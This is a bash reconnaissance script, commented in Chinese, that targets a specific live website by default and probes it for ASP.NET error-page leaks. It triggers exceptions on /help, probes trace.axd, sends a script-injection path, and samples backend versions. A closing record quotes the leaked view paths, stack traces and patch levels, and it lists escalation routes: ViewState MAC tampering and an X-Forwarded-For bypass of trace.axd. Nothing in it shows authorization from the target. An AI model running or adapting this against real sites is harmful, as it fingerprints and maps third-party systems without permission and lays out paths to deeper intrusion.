#!/usr/bin/env bash
# ASP.NET MVC customErrors=Off → 异常页泄露视图路径/调用栈/版本（三触发点版）
# 前置：目标可达；无需认证；只读 GET。
# 用法: bash aspnet_customerrors_leak.sh [https://TARGET]
set -u
T="${1:-https://rank.eudemons.com}"
T="${T%/}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

echo '== 0) 指纹头 =='
curl -sS -o /dev/null -D - -A "$UA" "$T/" \
  | grep -iE '^(HTTP/|server:|x-aspnet|x-powered-by|x-aspnetmvc)'

echo
echo '== 1) /help 触发未处理异常（主判据）=='
code=$(curl -sS -o help.html -w '%{http_code}' -A "$UA" "$T/help")
size=$(wc -c < help.html)
echo "HTTP $code  size $size"
grep -aoE '未找到视图[^<]{0,60}|搜索了以下位置|~/Areas/[^<" ]+|~/Views/[^<" ]+|System\.[A-Za-z.]+Exception|Microsoft \.NET Framework 版本:[0-9.]+|ASP\.NET 版本:[0-9.]+' help.html | head -n 40

echo
echo '== 2) /help/Index 与 /help/Api 复现（排除偶发）=='
for p in /help/Index /help/Api/GET-api-enmy-Index; do
  printf '%-40s ' "$p"
  curl -sS -o /dev/null -w 'HTTP %{http_code}  size %{size_download}\n' -A "$UA" "$T$p"
done

echo
echo '== 3) 404 自定义错误页（不抛异常也能拿版本）=='
curl -sS -o nf.html -w 'HTTP %{http_code}  size %{size_download}\n' -A "$UA" "$T/nonexistent-$RANDOM"
grep -aoE '请求的 URL: *[^<]*|ASP\.NET 版本:[0-9.]+' nf.html | head -n 5

echo
echo '== 4) trace.axd 探测（403=已启用但远程受限，404=未启用）=='
curl -sS -o trace.html -w 'HTTP %{http_code}  size %{size_download}\n' -A "$UA" "$T/trace.axd"
grep -aoE '跟踪错误|禁止远程查看 trace.axd[^<]*|ASP\.NET 版本:[0-9.]+' trace.html | head -n 5

echo
echo '== 5) 非法 Request.Path 触发第二个异常详情页（400）=='
curl -sS -o badpath.html -w 'HTTP %{http_code}  size %{size_download}\n' -A "$UA" \
  "$T/zzq%22%3E%3Cscript%3Ealert(1)%3C/script%3E"
grep -aoE 'System\.Web\.HttpException[^<]{0,120}|潜在危险的 Request\.Path[^<]{0,40}|ASP\.NET 版本:[0-9.]+' badpath.html | head -n 5

echo
echo '== 6) 多次取样看后端池版本是否交替（至少 3 次，间隔 5s）=='
for i in 1 2 3; do
  curl -sS -o "rep_$i.html" -A "$UA" "$T/help"
  printf 'sample %d: ' "$i"
  grep -aoE 'ASP\.NET 版本:[0-9.]+' "rep_$i.html" | head -n 1
  sleep 5
done

echo
echo '判据: 步骤1 HTTP 500 且页面含「未找到视图 / 搜索了以下位置 / ~/Areas/... / System.Web.Mvc / ASP.NET 版本」即成立；'
echo '      步骤4 返回 403（非 404）⇒ Trace 已启用但 localOnly；步骤5 400 + HttpException ⇒ 第二类异常页同样泄露。'

# ─────────────────────────────────────────────────────────────
# 2026-11-10 复核记录（实测回显原文摘要）
#
# [A] GET /help
#   HTTP/2 500, content-type: text/html; charset=utf-8, content-length: 12394
#   System.InvalidOperationException: 未找到视图“Index”或其母版视图，或没有视图引擎支持搜索的位置。搜索了以下位置:
#     ~/Areas/HelpPage/Views/Help/Index.Index.aspx ... ~/Views/Shared/Index.cshtml
#   堆栈跟踪: System.Web.Mvc.ViewResult.FindView(...)
#   版本信息: Microsoft .NET Framework 版本:4.0.30319; ASP.NET 版本:4.8.4494.0
#
# [B] GET /trace.axd
#   HTTP/2 403, content-length: 3323
#   跟踪错误 … 当前跟踪设置禁止远程查看 trace.axd (出于安全原因) …
#   版本信息: Microsoft .NET Framework 版本:4.0.30319; ASP.NET 版本:4.8.4762.0
#   → 403 而非 404 说明 <trace enabled="true" localOnly="true"/>；版本行与 /help 不同 ⇒ 另一台后端
#
# [C] GET /zzq%22%3E%3Cscript%3Ealert(1)%3C/script%3E
#   HTTP/2 400, content-length: 3706
#   System.Web.HttpException: 从客户端(>)中检测到有潜在危险的 Request.Path 值
#   + 完整堆栈 + ASP.NET 版本
#   → 请求校验生效、URL 未反射，不是 XSS；价值仅在于又一条异常详情页
#
# [D] /help 间隔 5s 取样 3 次：3/3 均 500/12394B，但版本在 4.8.4494.0 与 4.8.4762.0 间交替
#   → openresty 后端池至少两台且补丁级不一致
#
# 影响边界：只拿到框架补丁级、MVC 视图目录结构、调用栈；未取到源码/配置/凭据 → 定级 low。
# 升级路径见同靶标条目：篡改 __VIEWSTATE 验 MAC、XFF 验 trace.axd localOnly 绕过。
# ─────────────────────────────────────────────────────────────
